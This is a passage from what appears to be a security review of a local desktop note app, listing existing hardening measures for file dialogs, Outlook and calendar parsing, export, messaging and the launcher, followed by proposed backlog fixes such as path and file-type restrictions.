11. **Native file dialog**: the path comes only from the child process, never from the
    request. The child runs as an argv list (no shell) with `python -I`, with a timeout, and
    falls back to the folder browser on any failure.
12. **The .msg reader** follows every chain with a seen-set and a cap, checks sizes against the
    file, and is capped at 30 MB (P10). The saved file name is fixed (`<task>/<id>.msg`). The
    **.ics reader** refuses non-calendars, caps attendees and agenda length, and accepts only
    known meeting providers' `https://` join links (P10).
13. **Export**: the file carries its own CSP (no scripts, no network). Only the app's own
    images are inlined, after a type check; other images become links or text (P9).
14. **Windows messaging**: BroadcastChannel is same-origin by definition. The diagram frame and
    its client each check the message's `source` and `origin` and post to the exact origin
    (`frame-listener.js:12`, `frame-client.js:26-28`).
15. **Launcher**: it binds `127.0.0.1` only. It probes without a proxy and opens a fixed URL.
    `pythonw` has no `print`/`input` paths, and errors go to a message box and the log. Static
    files use an explicit MIME table, and SQL identifiers come only from fixed allowlists, with
    values always bound.

## Suggested backlog lines (medium and higher; not added until Tyson agrees)

- [ ] API requests by kind: a note can't make the server touch a path or hold a stream: `/api/` refuses any `Sec-Fetch-Dest` but `empty` (`/api/image` also takes `image`), Markdown images may only be `http(s)` or `/api/image?id=N`, and the folder and file paths refuse UNC and device paths (SEC-001, SEC-002)
- [ ] Safe file opening: Open File refuses programs and scripts (`.exe`, `.bat`, `.hta`, `.lnk`, `.ps1`, `.js` and the like), and folders can only be linked or browsed inside the OneDrive folders (SEC-003, SEC-004)
- [ ] Safe .msg reading: an Outlook file is read with a cap on the bytes read across all its streams, and before the database is locked, so a crafted one can't freeze the app (SEC-013)
